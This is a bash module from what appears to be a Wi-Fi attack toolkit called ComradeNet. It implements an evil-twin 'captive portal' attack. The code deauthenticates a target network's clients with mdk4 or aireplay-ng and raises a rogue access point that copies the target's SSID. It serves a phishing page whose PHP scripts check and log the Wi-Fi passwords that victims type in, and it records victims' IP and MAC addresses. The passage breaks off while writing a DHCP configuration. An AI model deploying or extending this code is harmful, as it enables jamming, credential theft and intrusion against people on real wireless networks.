#!/usr/bin/env bash

# ============================================================ #
# =============== < Captive Portal Parameters > ============== #
# ============================================================ #
CaptivePortalState="Not Ready"

CaptivePortalPassLog="$COMRADENETPath/attacks/Captive Portal/pwdlog"
CaptivePortalNetLog="$COMRADENETPath/attacks/Captive Portal/netlog"

# kea-dhcp4's memfile lease backend refuses any lease-database path outside
# /var/lib/kea (hardcoded restriction, also the only path the distro's
# kea-dhcp4 AppArmor profile grants write access to), so the lease file
# can't live under COMRADENETWorkspacePath like the rest of the attack's state.
CaptivePortalKeaLeases="/var/lib/kea/kea-leases4.csv"

# ============= < Virtual Network Configuration > ============ #
# To avoid collapsing with an already existing network,
# we'll use a somewhat uncommon network and server IP.
CaptivePortalGatewayAddress="10.254.254.1"
CaptivePortalGatewayNetwork=${CaptivePortalGatewayAddress%.*}
CaptivePortalGatewayPoolStart=100
CaptivePortalGatewayPoolEnd=254


# ============================================================ #
# ============== < Captive Portal Subroutines > ============== #
# ============================================================ #
captive_portal_unset_jammer_interface() {
  if [ ! "$CaptivePortalJammerInterface" ]; then
    CaptivePortalJammerInterfaceOriginal=""
    return 1
  fi

  # Deallocate the interface from ComradeNetInterfaces so it can be reused.
  comradenet_deallocate_interface "$CaptivePortalJammerInterface" 2>/dev/null

  CaptivePortalJammerInterface=""
  CaptivePortalJammerInterfaceOriginal=""

  # Check if we're automatically selecting the interface & skip
  # this one if so to take the user back properly.
  local interfacesAvailable
  readarray -t interfacesAvailable < <(attack_targetting_interfaces)

  if [ ${#interfacesAvailable[@]} -le 1 ]; then return 2; fi
}

captive_portal_set_jammer_interface() {
  if [ "$CaptivePortalJammerInterface" ]; then return 0; fi

  if [ ! "$CaptivePortalJammerInterfaceOriginal" ]; then
    echo "Running get jammer interface." >> $COMRADENETOutputDevice
    if [ "$COMRADENETJammerInterface" ]; then
      ComradeNetInterfaceSelected="$COMRADENETJammerInterface"
    elif ! comradenet_get_interface attack_targetting_interfaces \
      "$CaptivePortalJammerInterfaceQuery"; then
      echo "Failed to get jammer interface" >> $COMRADENETOutputDevice
      return 1
    fi
    CaptivePortalJammerInterfaceOriginal=$ComradeNetInterfaceSelected
  fi

  local selectedInterface=$CaptivePortalJammerInterfaceOriginal

  if ! comradenet_allocate_interface $selectedInterface; then
    echo "Failed to allocate jammer interface" >> $COMRADENETOutputDevice
    return 2
  fi

  echo "Succeeded get jammer interface." >> $COMRADENETOutputDevice
  # Get the actual interface to use (renamed or original)
  if interface_is_real "$selectedInterface"; then
    CaptivePortalJammerInterface="$selectedInterface"
  else
    CaptivePortalJammerInterface=${ComradeNetInterfaces[$selectedInterface]}
  fi
}

captive_portal_ap_interfaces() {
  interface_list_wireless
  local interface
  for interface in "${InterfaceListWireless[@]}"; do
    echo "$interface"
  done
}

captive_portal_unset_ap_interface() {
  if [ ! "$CaptivePortalAccessPointInterface" ]; then
    CaptivePortalAccessPointInterfaceOriginal=""
    return 1
  fi

  # Check if it's a virtual interface (ends with 'v')
  if [[ "$CaptivePortalAccessPointInterface" == *v ]]; then
    if [ -n "$CaptivePortalAccessPointInterface" ] && interface_physical "$CaptivePortalAccessPointInterface"; then
      if ! iw dev "$CaptivePortalAccessPointInterface" del \
        &>> $COMRADENETOutputDevice; then
        echo "Warning: Unable to remove virtual interface $CaptivePortalAccessPointInterface" >> $COMRADENETOutputDevice
      fi
    fi
  else
    # Non-virtual: deallocate the interface from ComradeNetInterfaces so it can be reused.
    comradenet_deallocate_interface "$CaptivePortalAccessPointInterface" 2>/dev/null
  fi

  CaptivePortalAccessPointInterface=""
  CaptivePortalAccessPointInterfaceOriginal=""
}

captive_portal_set_ap_interface() {
  if [ "$CaptivePortalAccessPointInterface" ]; then return 0; fi

  if [ ! "$CaptivePortalAccessPointInterfaceOriginal" ]; then
    echo "Running get ap interface." >> $COMRADENETOutputDevice
    if [ "$COMRADENETAPInterface" ]; then
      ComradeNetInterfaceSelected="$COMRADENETAPInterface"
    elif [ "$COMRADENETPortalInterface" ]; then
      # Interface picked before the attack menu for the fake access point.
      ComradeNetInterfaceSelected="$COMRADENETPortalInterface"
    elif ! comradenet_get_interface captive_portal_ap_interfaces \
      "$CaptivePortalAccessPointInterfaceQuery"; then
      echo "Failed to get ap interface" >> $COMRADENETOutputDevice
      return 1
    fi
    CaptivePortalAccessPointInterfaceOriginal=$ComradeNetInterfaceSelected
  fi

  local selectedInterface=$CaptivePortalAccessPointInterfaceOriginal

  if ! comradenet_allocate_interface $selectedInterface; then
    echo "Failed to allocate ap interface" >> $COMRADENETOutputDevice
    return 2
  fi

  echo "Succeeded get ap interface." >> $COMRADENETOutputDevice
  # Get the actual interface to use (renamed or original)
  if interface_is_real "$selectedInterface"; then
    CaptivePortalAccessPointInterface="$selectedInterface"
  else
    CaptivePortalAccessPointInterface=${ComradeNetInterfaces[$selectedInterface]}
  fi

  # If interfaces are the same, we need an independent virtual interface.
  if [ "$CaptivePortalAccessPointInterface" = \
    "$CaptivePortalJammerInterface" ]; then
    # TODO: Make comradenet's interface services manage virtual interfaces.
    # Have comradenet_get_interface return a virutal interface if the primary
    # interface is in used by something else (virtual reservation?).
    echo "Virtual interface required, attempting." >> $COMRADENETOutputDevice
    # Use the renamed interface (the key that maps to original), not the original
    local physicalInterface="$selectedInterface"
    if ! interface_is_real "$selectedInterface"; then
      # selectedInterface is renamed, use it directly
      physicalInterface="$selectedInterface"
    fi
    if ! iw dev "$physicalInterface" interface \
      add "${physicalInterface}v" type managed \
      2>> $COMRADENETOutputDevice; then
      echo -e "$COMRADENETVLine $CaptivePortalCannotStartInterfaceError"
      sleep 5
      return 2
    fi
    echo "Virtual interface created successfully." >> $COMRADENETOutputDevice

    # Keep NetworkManager off the freshly created virtual interface. The
    # virtual AP interface shares a single radio (phy) with the jammer's
    # monitor interface; if NM manages it, its periodic background scans
    # yank that radio off the fixed channel, and airodump-ng on the monitor
    # interface starts reporting "fixed channel <iface>: -1". Hold it down
    # until the AP service brings it up on its own channel.
    if [ -x "$(command -v nmcli)" ]; then
      nmcli device set "${physicalInterface}v" managed no \
        &>> $COMRADENETOutputDevice
    fi
    ip link set "${physicalInterface}v" down &>> $COMRADENETOutputDevice

    CaptivePortalAccessPointInterface=${physicalInterface}v
  fi
}

# Reports whether a channel number is valid and, if the access point
# interface's bands are known, whether that interface can operate on it.
captive_portal_channel_supported() {
  local channel="$1"
  local bands="$2"

  if [ "$channel" -ge 1 ] 2>/dev/null && [ "$channel" -le 14 ] 2>/dev/null; then
    [ "$bands" = "unknown" ] && return 0
    [[ "$bands" == *"2.4GHz"* ]] && return 0
    return 1
  fi

  if [ "$channel" -ge 36 ] 2>/dev/null && [ "$channel" -le 177 ] 2>/dev/null; then
    [ "$bands" = "unknown" ] && return 0
    [[ "$bands" == *"5GHz"* ]] && return 0
    return 1
  fi

  return 1
}

captive_portal_unset_ap_channel() {
  if [ ! "$CaptivePortalAccessPointChannel" ]; then return 1; fi

  CaptivePortalAccessPointChannel=""

  # Since we auto-select when on auto, trigger the undo-chain.
  if [ "$COMRADENETAuto" ]; then return 2; fi
}

# Lets the operator run the rogue access point on a different channel (and
# band) than the target. The jammer always stays on the target's channel, so
# clients can be deauthenticated on 5GHz while the evil twin is served on the
# longer-range, less-regulated 2.4GHz band (or vice versa).
captive_portal_set_ap_channel() {
  if [ "$CaptivePortalAccessPointChannel" ]; then return 0; fi

  captive_portal_unset_ap_channel

  # Auto mode: honor --ap-channel, otherwise mirror the target's channel.
  if [ "$COMRADENETAuto" ]; then
    local autoChannel="${COMRADENETAPChannel:-$ComradeNetTargetChannel}"

    # Validate against the AP interface's bands so auto mode fails loudly here
    # (e.g. a 2.4GHz-only card asked to host a 5GHz channel) instead of dying
    # silently at hostapd with the DHCP/web services left with no interface.
    interface_bands "$CaptivePortalAccessPointInterface" 2>/dev/null
    local autoBands="${InterfaceBands:-unknown}"
    if ! captive_portal_channel_supported "$autoChannel" "$autoBands"; then
      comradenet_conditional_bail "$CaptivePortalAPChannelUnsupportedAutoError"
      return 2
    fi

    CaptivePortalAccessPointChannel="$autoChannel"
    return 0
  fi

  interface_bands "$CaptivePortalAccessPointInterface" 2>/dev/null
  local apBands="${InterfaceBands:-unknown}"

  # Loop the option menu so backing out of the custom-channel entry (0)
  # returns here instead of aborting the whole step.
  local channelNotice=""
  while true; do
    comradenet_header

    echo -e "$COMRADENETVLine $CaptivePortalAPChannelQuery"
    echo

    comradenet_target_show

    # A guard (e.g. target band unsupported by the AP interface) leaves a
    # notice here that persists across the screen redraw until resolved.
    if [ "$channelNotice" ]; then
      echo -e "$COMRADENETVLine $channelNotice"
      echo
    fi

    local choices=(
      "$CaptivePortalAPChannelTargetOption"
      "$CaptivePortalAPChannelCustomOption"
      "$COMRADENETGeneralBackOption"
    )

    io_query_choice "" choices[@]

    echo

    case "$IOQueryChoice" in
      "$CaptivePortalAPChannelTargetOption")
        # The AP interface may not support the target's band (e.g. a 2.4GHz-only
        # card against a 5GHz target). Catch it here instead of failing later at
        # hostapd, and steer the user to a custom channel on a supported band.
        if ! captive_portal_channel_supported "$ComradeNetTargetChannel" "$apBands"; then
          channelNotice="$CaptivePortalAPChannelUnsupportedWarning"
          continue
        fi
        channelNotice=""
        CaptivePortalAccessPointChannel="$ComradeNetTargetChannel"
        break
        ;;
      "$CaptivePortalAPChannelCustomOption")
        local customChannel=""
        local channelError=""
        local customBack=""
        while [ ! "$customChannel" ]; do
          # Redraw a clean screen on every attempt so this prompt matches the
          # rest of the interface (header + target block + input examples).
          comradenet_header

          echo -e "$COMRADENETVLine $CaptivePortalAPChannelQuery"
          echo

          comradenet_target_show

          echo -e "$COMRADENETVLine $CaptivePortalAPChannelCustomNotice"
          echo
          echo -e "     $CaptivePortalAPChannelExampleTip ${CBlu}6$CClr, ${CBlu}11$CClr (2.4GHz)"
          echo -e "     $CaptivePortalAPChannelExampleTip ${CBlu}36$CClr, ${CBlu}149$CClr (5GHz)"
          echo -e "     $CaptivePortalAPChannelBandsTip $CClr$apBands"
          echo -e "${CSRed}[${CSYel}0${CSRed}]${CClr} $COMRADENETGeneralBackOption"
          echo

          if [ "$channelError" ]; then
            echo -e "$COMRADENETVLine $CaptivePortalAPChannelInvalidError"
            echo
          fi

          echo -ne "$COMRADENETPrompt"
          read customChannel

          # 0 returns to the channel-option menu above.
          if [ "$customChannel" = "0" ]; then
            customBack=1
            break
          fi

          if ! [[ "$customChannel" =~ ^[0-9]+$ ]] || \
            ! captive_portal_channel_supported "$customChannel" "$apBands"; then
            channelError=1
            customChannel=""
          fi
        done

        # Chose to go back: re-display the option menu.
        if [ "$customBack" ]; then continue; fi

        echo

        CaptivePortalAccessPointChannel="$customChannel"
        break
        ;;
      "$COMRADENETGeneralBackOption")
        captive_portal_unset_ap_channel
        return -1
        ;;
      *)
        captive_portal_unset_ap_channel
        return 1
        ;;
    esac
  done

  # Warn when the chosen band differs from the target's while the jammer and
  # access point share a single radio, which cannot cover both at once.
  local targetChannel=$(echo "$ComradeNetTargetChannel" | grep -oE '[0-9]+' | head -1)
  local apChannel=$(echo "$CaptivePortalAccessPointChannel" | grep -oE '[0-9]+' | head -1)
  local targetIs5=0 apIs5=0
  [ "$targetChannel" -gt 14 ] 2>/dev/null && targetIs5=1
  [ "$apChannel" -gt 14 ] 2>/dev/null && apIs5=1
  if [ "$targetIs5" != "$apIs5" ]; then
    interface_physical "$CaptivePortalAccessPointInterface"
    local apPhysical="$InterfacePhysical"
    interface_physical "$CaptivePortalJammerInterface"
    local jammerPhysical="$InterfacePhysical"
    if [ "$apPhysical" ] && [ "$apPhysical" = "$jammerPhysical" ]; then
      echo -e "$COMRADENETVLine $CaptivePortalAPChannelSharedRadioWarning"
      sleep 5
    fi
  fi
}

function captive_portal_unset_deauth_method() {
  if [ ! "$CaptivePortalJammerType" ]; then return 1; fi

  CaptivePortalJammerType=""
  option_deauth=""

  # Since we're auto-selecting when on auto, trigger undo-chain.
  if [ "$COMRADENETAuto" ]; then return 2; fi
}

function captive_portal_set_deauth_method() {
  if [ "$CaptivePortalJammerType" ]; then
    option_deauth="$CaptivePortalJammerType"
    return 0
  fi
  if ! interface_is_wireless "$CaptivePortalAccessPointInterface"; then
    return 0
  fi

  captive_portal_unset_deauth_method

  if [ "$COMRADENETAuto" ]; then
    if [ "$COMRADENETDeauthMethod" = "mdk4" ]; then
      option_deauth=1
    else
      option_deauth=2  # Default to aireplay-ng in auto mode until mdk4's traffic-wait issue is fixed upstream.
    fi
    echo -e "$COMRADENETVLine Auto-selected deauthentication method: $([ "$option_deauth" = 1 ] && echo mdk4 || echo aireplay-ng)"
  else
    comradenet_header

    echo -e "$COMRADENETVLine ${CClr}Select a method of deauthentication\n${CClr}"
    echo -e "${CSRed}[${CSYel}1${CSRed}]${CClr} mdk4${CClr}"
    echo -e "${CSRed}[${CSYel}2${CSRed}]${CClr} aireplay${CClr}"
    read -p $'\e[0;31m[\e[1;34mcomradenet\e[1;33m@\e[1;37m'"$HOSTNAME"$'\e[0;31m]\e[0;31m-\e[0;31m[\e[1;33m~\e[0;31m] \e[0m' option_deauth
  fi

  CaptivePortalJammerType="$option_deauth"
}

function captive_portal_unset_deauth_target() {
  # Drop the cached client-scan result so the next time we land on the
  # deauth-target step (e.g. after going back and re-picking an interface)
  # the station scan runs again instead of reusing stale results.
  ComradeNetTargetClientsScanned=""

  if [ ! "$CaptivePortalTargetClients" ]; then return 1; fi
  CaptivePortalTargetClients=""
}

function captive_portal_set_deauth_target() {
  if [ "$CaptivePortalTargetClients" ]; then return 0; fi

  captive_portal_unset_deauth_target

  if [ "$COMRADENETAuto" ] || ! interface_is_wireless "$CaptivePortalJammerInterface"; then
    CaptivePortalTargetClients="broadcast"
    return 0
  fi

  if [ "$ComradeNetTargetClientsScanned" != "${ComradeNetTargetMAC^^}:$ComradeNetTargetChannel" ]; then
    echo -e "$COMRADENETVLine $COMRADENETStartingScannerNotice"
    comradenet_target_scan_clients \
      "$CaptivePortalJammerInterface" "$ComradeNetTargetMAC" "$ComradeNetTargetChannel"
  fi

  local broadcastCapable=0
  if [ "$CaptivePortalJammerType" = "2" ]; then
    broadcastCapable=1
  fi

  local selectedClients
  if ! comradenet_target_select_clients selectedClients "$broadcastCapable"; then
    return 1
  fi
  CaptivePortalTargetClients="${selectedClients:-broadcast}"
}

function captive_portal_unset_ap_service() {
  if [ ! "$CaptivePortalAPService" ]; then return 1; fi

  CaptivePortalAPService=""

  # Since we're auto-selecting when on auto, trigger undo-chain.
  if [ "$COMRADENETAuto" ]; then return 2; fi

  if ! interface_is_wireless "$CaptivePortalAccessPointInterface"; then
    return 3;
  fi
}

function captive_portal_set_ap_service() {
  if [ "$CaptivePortalAPService" ]; then
    if ! type -t ap_service_start &> /dev/null; then
      # AP Service: Load the service's helper routines.
      source "$COMRADENETLibPath/ap/$CaptivePortalAPService.sh"
    fi
    return 0
  fi
  if ! interface_is_wireless "$CaptivePortalAccessPointInterface"; then
    return 0
  fi

  captive_portal_unset_ap_service

  local -r CaptivePortalAPChannelEffective="${CaptivePortalAccessPointChannel:-$ComradeNetTargetChannel}"

  if [ "$COMRADENETAuto" ]; then
    if [ "$COMRADENETAPService" ]; then
      CaptivePortalAPService="$COMRADENETAPService"
    # DFS channels (52-64, 100-144) require airbase-ng since hostapd
    # needs driver CAC/radar support which USB adapters lack. The check
    # uses the rogue AP's channel, which may differ from the target's.
    elif [ "$CaptivePortalAPChannelEffective" -ge 52 -a "$CaptivePortalAPChannelEffective" -le 64 ] 2>/dev/null || \
         [ "$CaptivePortalAPChannelEffective" -ge 100 -a "$CaptivePortalAPChannelEffective" -le 144 ] 2>/dev/null; then
      CaptivePortalAPService="airbase-ng"
    else
      CaptivePortalAPService="hostapd"
    fi
  else
    comradenet_header

    echo -e "$COMRADENETVLine $CaptivePortalAPServiceQuery"
    echo


    comradenet_target_show

    local choices=(
      "$CaptivePortalAPServiceHostapdOption"
      "$CaptivePortalAPServiceAirbaseOption"
      "$COMRADENETGeneralBackOption"
    )
    io_query_choice "" choices[@]

    echo

    case "$IOQueryChoice" in
      "$CaptivePortalAPServiceHostapdOption")
        CaptivePortalAPService="hostapd" ;;
      "$CaptivePortalAPServiceAirbaseOption")
        CaptivePortalAPService="airbase-ng" ;;
      "$COMRADENETGeneralBackOption")
        return 1
        ;;
    *)
      comradenet_conditional_bail "Invalid AP service selected!"
      return 1
      ;;
    esac
  fi

  # AP Service: Load the service's helper routines.
  source "$COMRADENETLibPath/ap/$CaptivePortalAPService.sh"
}

captive_portal_run_certificate_generator() {
  comradenet_window_open "" \
    "Generating Self-Signed SSL Certificate" "" "#000000" "#CCCCCC" \
    "openssl req -subj '/CN=captive.gateway.lan/O=CaptivePortal/OU=Networking/C=US' -new -newkey rsa:2048 -days 365 -nodes -x509 -keyout \"$COMRADENETWorkspacePath/server.pem\" -out \"$COMRADENETWorkspacePath/server.pem\""
    # Details -> https://www.openssl.org/docs/manmaster/apps/openssl.html
  chmod 400 "$COMRADENETWorkspacePath/server.pem"
}

captive_portal_unset_certificate() {
  if [ ! "$CaptivePortalSSL" ]; then return 1; fi
  # WARNING: The server configuration depends on whether the certificate
  # file exists and is positioned in the proper location. The check above
  # could unsynchronize with the certificate file if we're not careful!
  sandbox_remove_workfile "$COMRADENETWorkspacePath/server.pem"
  CaptivePortalSSL=""

  # Since we're auto-selecting when on auto, trigger undo-chain.
  if [ "$COMRADENETAuto" ]; then return 2; fi
}

# Create Self-Signed SSL Certificate
captive_portal_set_certificate() {
  if [ \
      "$CaptivePortalSSL" = "disabled" -o \
      "$CaptivePortalSSL" = "enabled" -a \
      -f "$COMRADENETWorkspacePath/server.pem" ]; then
    echo "Captive Portal SSL mode already set to $CaptivePortalSSL!" \
      >> $COMRADENETOutputDevice
    return 0
  fi

  # TODO: This is temporary solution, refactor this.
  if [ "$CaptivePortalSSL" = "enabled" ]; then
    local -r restoring=true
  fi

  captive_portal_unset_certificate

  # Check existance of ssl certificate within comradenet with file size > 0
  # If user-supplied (fancy) certificate exists, copy it to comradenet.
  if [ \
    -f "$COMRADENETPath/attacks/Captive Portal/certificate/server.pem" -a \
    -s "$COMRADENETPath/attacks/Captive Portal/certificate/server.pem" \
    ]; then
    cp "$COMRADENETPath/attacks/Captive Portal/certificate/server.pem" \
      "$COMRADENETWorkspacePath/server.pem"

    CaptivePortalSSL="enabled" # Enabled if sourcing user certificate

    echo "Captive Portal certificate was user supplied, skipping query!" \
      >> $COMRADENETOutputDevice
    return 0
  fi


  # Check if we're restoring and we need to re-create certificate.
  if [ "$restoring" ]; then
    if ! captive_portal_run_certificate_generator; then
      comradenet_conditional_bail "cert-gen failed!"
      return 2
    fi
    CaptivePortalSSL="enabled"
    return 0
  fi


  if [ "$COMRADENETAuto" ]; then
    CaptivePortalSSL="disabled"
  else
    local choices=(
      "$CaptivePortalCertificateSourceGenerateOption"
      "$CaptivePortalCertificateSourceRescanOption"
      "$CaptivePortalCertificateSourceDisabledOption"
      "$COMRADENETGeneralBackOption"
    )

    io_query_choice "$CaptivePortalCertificateSourceQuery" choices[@]

    echo

    case "$IOQueryChoice" in
      "$CaptivePortalCertificateSourceGenerateOption")
        # If cert generator fails, gtfo, something broke!
        if ! captive_portal_run_certificate_generator; then
          comradenet_conditional_bail "cert-gen failed!"
          return 2
        fi
        CaptivePortalSSL="enabled"
        ;;

      "$CaptivePortalCertificateSourceRescanOption")
        captive_portal_set_certificate
        return $?
        ;;

      "$CaptivePortalCertificateSourceDisabledOption")
        CaptivePortalSSL="disabled"
        ;;

      "$COMRADENETGeneralBackOption")
        return 1
        ;;
      *)
        comradenet_conditional_bail "Unknown cert-gen option!"
        return 2
        ;;
    esac
  fi
}

captive_portal_unset_connectivity() {
  if [ ! "$CaptivePortalConnectivity" ]; then return 1; fi
  CaptivePortalConnectivity=""

  # Since we're auto-selecting when on auto, trigger undo-chain.
  if [ "$COMRADENETAuto" ]; then return 2; fi
}

captive_portal_set_connectivity() {
  if [ "$CaptivePortalConnectivity" ]; then return 0; fi

  captive_portal_unset_connectivity

  if [ "$COMRADENETAuto" ]; then
    CaptivePortalConnectivity="disconnected"
  else
    local choices=(
      "$CaptivePortalConnectivityDisconnectedOption"
      "$CaptivePortalConnectivityEmulatedOption"
      "$COMRADENETGeneralBackOption"
    )
    io_query_choice "$CaptivePortalConnectivityQuery" choices[@]

    case "$IOQueryChoice" in
      "$CaptivePortalConnectivityDisconnectedOption")
        CaptivePortalConnectivity="disconnected" ;;
      "$CaptivePortalConnectivityEmulatedOption")
        CaptivePortalConnectivity="emulated" ;;
      "$COMRADENETGeneralBackOption")
        return 1
        ;;
      *)
        comradenet_conditional_bail "Unknown connectivity option!"
        return 2
        ;;
    esac
  fi
}

captive_portal_unset_user_interface() {
  if [ -z "$CaptivePortalUserInterface" ]; then return 1; fi
  CaptivePortalUserInterface=""
}

captive_portal_set_user_interface() {
  local -r attackPath="$COMRADENETPath/attacks/Captive Portal"

  # Skip setting UI if one is selected and is a custom or a generic portal.
  if [ "$CaptivePortalUserInterface" != "" ] && [ \
    -d "$attackPath/sites/$CaptivePortalUserInterface.portal" -o \
    -f "$attackPath/generic/languages/$CaptivePortalUserInterface.lang" ]; then
    return 0
  fi

  captive_portal_unset_user_interface

  if [ "$COMRADENETAuto" ]; then
    # Auto mode: use generic English portal.
    if [ -f "$attackPath/generic/languages/English.lang" ]; then
      CaptivePortalUserInterface="English"
      return 0
    fi
    return 1
  fi

  local sites=()

  # Attempt adding generic portals only if the directory exists.
  if [ -d "$COMRADENETPath/attacks/Captive Portal/generic/languages" ]; then
    # Normalize the names of the generic portals for presentation.
    for site in "$COMRADENETPath/attacks/Captive Portal/generic/languages/"*.lang; do
      sites+=("${CaptivePortalGenericInterfaceOption}_$(basename "${site%.lang}")")
    done
  fi

  # Attempt adding custom portals only if the directory exists.
  if [ -d "$COMRADENETPath/attacks/Captive Portal/sites" ]; then
    # Retrieve available portal sites and strip the .portal extension.
    for site in "$COMRADENETPath/attacks/Captive Portal/sites/"*.portal; do
      sites+=("$(basename "${site%.portal}")")
    done
  fi

  local sitesIdentifier=("${sites[@]/_*/}" "$COMRADENETGeneralBackOption")
  local sitesLanguage=("${sites[@]/*_/}")

  format_center_dynamic "$CRed[$CYel%02d$CRed]$CClr %-44b $CBlu%10s$CClr"
  local queryFieldOptionsFormat=$FormatCenterDynamic

  comradenet_header

  echo -e "$COMRADENETVLine $CaptivePortalUIQuery"

  echo

  comradenet_target_show "$ComradeNetTargetSSID" "$ComradeNetTargetEncryption" \
    "$ComradeNetTargetChannel" "$ComradeNetTargetMAC" "$ComradeNetTargetMaker"

  io_query_format_fields "" "$queryFieldOptionsFormat\n" \
    sitesIdentifier[@] sitesLanguage[@]

  echo

  local site="${IOQueryFormatFields[0]}"
  local siteLanguage="${IOQueryFormatFields[1]}"
  local siteIdentifier="${site}_${siteLanguage}"

  case "$site" in
    "$CaptivePortalGenericInterfaceOption")
      CaptivePortalUserInterface=$siteLanguage
    #  source "$COMRADENETPath/attacks/Captive Portal/generic/languages/$siteLanguage.lang"
    #  captive_portal_generic
      ;;
    "$COMRADENETGeneralBackOption")
      captive_portal_unset_user_interface
      return 1
      ;;
    *)
      CaptivePortalUserInterface=$siteIdentifier
      ;;
  esac
}


captive_portal_get_client_IP() {
  if [ -f "$CaptivePortalPassLog/$ComradeNetTargetSSIDClean-$ComradeNetTargetMAC-IP.log" ]; then
    MatchedClientIP=$(
      cat "$CaptivePortalPassLog/$ComradeNetTargetSSIDClean-$ComradeNetTargetMAC-IP.log" | \
        sed '/^\s*$/d' | tail -n 1 | head -n 1
    )
  else
    MatchedClientIP="unknown"
  fi

  echo $MatchedClientIP
}

captive_portal_get_IP_MAC() {
  if [ -f "$CaptivePortalPassLog/$ComradeNetTargetSSIDClean-$ComradeNetTargetMAC-IP.log" ] && \
    [ "$(captive_portal_get_client_IP)" != "" ] && \
    [ -f "$CaptivePortalKeaLeases" ]; then
    local IP=$(captive_portal_get_client_IP)
    local MatchedClientMAC=$(
      awk -F, -v ip="$IP" 'NR>1 && $1==ip {mac=$2} END{print mac}' \
        "$CaptivePortalKeaLeases" | \
        tr [:upper:] [:lower:]
    )
    if [ "$(echo $MatchedClientMAC | wc -m)" != "18" ]; then
      local MatchedClientMAC="xx:xx:xx:xx:xx:xx"
    fi
  else
    local MatchedClientMAC="unknown"
  fi
  echo $MatchedClientMAC
}

captive_portal_get_MAC_brand() {
  if [ "$(captive_portal_get_IP_MAC)" != "" ]; then
    local MACManufacturer=$( macchanger -l | \
      grep "$(echo "$(captive_portal_get_IP_MAC)" | cut -d ":" -f -3)" | \
      cut -d " " -f 5-)
    if echo "$MACManufacturer" | grep -q x; then
      local MACManufacturer="unknown"
    fi
  else
    local MACManufacturer="unknown"
  fi

  echo $MACManufacturer
}


captive_portal_unset_attack() {
  sandbox_remove_workfile \
    "$COMRADENETWorkspacePath/captive_portal_authenticator.sh"
  sandbox_remove_workfile \
    "$COMRADENETWorkspacePath/comradenet_captive_portal_dns.py"
  sandbox_remove_workfile "$COMRADENETWorkspacePath/lighttpd.conf"
  rm -f "$CaptivePortalKeaLeases" "$CaptivePortalKeaLeases.2"
  sandbox_remove_workfile "$COMRADENETWorkspacePath/captive_portal/check.php"
  sandbox_remove_workfile "$COMRADENETWorkspacePath/captive_portal"

  # Only reset the AP if one has been defined.
  if [ "$CaptivePortalAPService" -a "$(type -t ap_service_reset)" ]; then
    ap_service_reset
  fi
}

# Escape text for safe insertion into HTML. The target's SSID is chosen by
# whoever runs the access point, so it must never be inserted as markup.
captive_portal_html_escape() {
  printf '%s' "$1" | LC_ALL=C sed -e 's/&/\&amp;/g; s/</\&lt;/g; s/>/\&gt;/g; s/"/\&quot;/g' -e "s/'/\&#39;/g"
}

# Escape text for use as the replacement part of a sed s/// command, so it
# can't terminate the command and inject further sed commands (e.g. "e").
captive_portal_sed_replacement() {
  local escaped
  escaped=$(printf '%s' "$1" | LC_ALL=C sed -e 's/[\/&]/\\&/g')
  printf '%s' "${escaped//$'\n'/'\n'}"
}

# Create different settings required for the script
captive_portal_set_attack() {
  local -r attackPath="$COMRADENETPath/attacks/Captive Portal"
  # Load and set the captive portal user interface to the workspace.
  # Check whether it's a custom, generic, or invalid portal.
  if [ -d "$attackPath/sites/$CaptivePortalUserInterface.portal" ]; then
    cp -r "$attackPath/sites/$CaptivePortalUserInterface.portal" \
      "$COMRADENETWorkspacePath/captive_portal"
  elif [ -f "$attackPath/generic/languages/$CaptivePortalUserInterface.lang" ]; then
    source "$attackPath/generic/languages/$CaptivePortalUserInterface.lang"
    captive_portal_generic
  else
    return 1
  fi

  local sedSSID sedMAC sedChannel
  sedSSID=$(captive_portal_sed_replacement "$(captive_portal_html_escape "$ComradeNetTargetSSID")")
  sedMAC=$(captive_portal_sed_replacement "$(captive_portal_html_escape "$ComradeNetTargetMAC")")
  sedChannel=$(captive_portal_sed_replacement "$(captive_portal_html_escape "$ComradeNetTargetChannel")")

  find "$COMRADENETWorkspacePath/captive_portal/" -type f -exec \
    sed -i -e 's/$APTargetSSID/'"$sedSSID"'/g; s/$APTargetMAC/'"$sedMAC"'/g; s/$APTargetChannel/'"$sedChannel"'/g' {} \;


  # Add the PHP authenticator scripts, used to verify
  # password attempts from users using the web interface.
  local authenticatorFiles=("authenticator.php" "check.php" "update.php")

  for authenticatorFile in "${authenticatorFiles[@]}"; do
    cp "$COMRADENETPath/attacks/Captive Portal/lib/$authenticatorFile" \
      "$COMRADENETWorkspacePath/captive_portal/$authenticatorFile"
    sed -i -e 's/\$COMRADENETWorkspacePath/'"${COMRADENETWorkspacePath//\//\\\/}"'/g' \
      "$COMRADENETWorkspacePath/captive_portal/$authenticatorFile"
    chmod u+x "$COMRADENETWorkspacePath/captive_portal/$authenticatorFile"
  done

  # Add the files for captive portal internet connectivity checks.
  cp -r "$COMRADENETPath/attacks/Captive Portal/lib/connectivity responses/" \
    "$COMRADENETWorkspacePath/captive_portal/connectivity_responses"


  # AP Service: Prepare service for an attack.
  if [ "$CaptivePortalAPService" ]; then
    ap_service_prep \
      "$CaptivePortalAccessPointInterface" \
      "$CaptivePortalGatewayAddress" \
      "$ComradeNetTargetSSID" \
      "$ComradeNetTargetRogueMAC" \
      "${CaptivePortalAccessPointChannel:-$ComradeNetTargetChannel}"

    CaptivePortalAccessInterface=$APServiceAccessInterface
  fi


  # Generate the kea-dhcp4 configuration file, which is
  # used to provide DHCP service to rogue AP clients.
  local -r CaptivePortalKeaInterface=${CaptivePortalAccessInterface:-*}
  echo "\
{
  \"Dhcp4\": {
    \"interfaces-config\": {
      \"interfaces\": [ \"$CaptivePortalKeaInterface\" ]
    },
    \"lease-database\": {
      \"type\": \"memfile\",
      \"persist\": true,
      \"name\": \"$CaptivePortalKeaLeases\"
    },
    \"authoritative\": true,
    \"valid-lifetime\": 600,
    \"max-valid-lifetime\": 7200,
    \"subnet4\": [
      {
        \"id\": 1,
        \"subnet\": \"$CaptivePortalGatewayNetwork.0/24\",
        \"pools\": [ { \"pool\": \"$CaptivePortalGatewayNetwork.$CaptivePortalGatewayPoolStart - $CaptivePortalGatewayNetwork.$CaptivePortalGatewayPoolEnd\" } ],
        \"option-data\": [
          { \"name\": \"routers\", \"data\": \"$CaptivePortalGatewayAddress\" },
          { \"name\": \"domain-name-servers\", \"data\": \"$CaptivePortalGatewayAddress\" },
          { \"name\": \"subnet-mask\", \"data\": \"255.255.255.0\" },
          { \"name\": \"broadcast-address\", \"data\": \"$CaptivePortalGatewayNetwork.255\" }
        ]
      }
    ],
    \"loggers\": [
      {
        \"name\": \"kea-dhcp4\",
        \"output-options\": [ { \"output\": \"stdout\" } ],
        \"severity\": \"INFO\"
      }
    ]
  }
}\
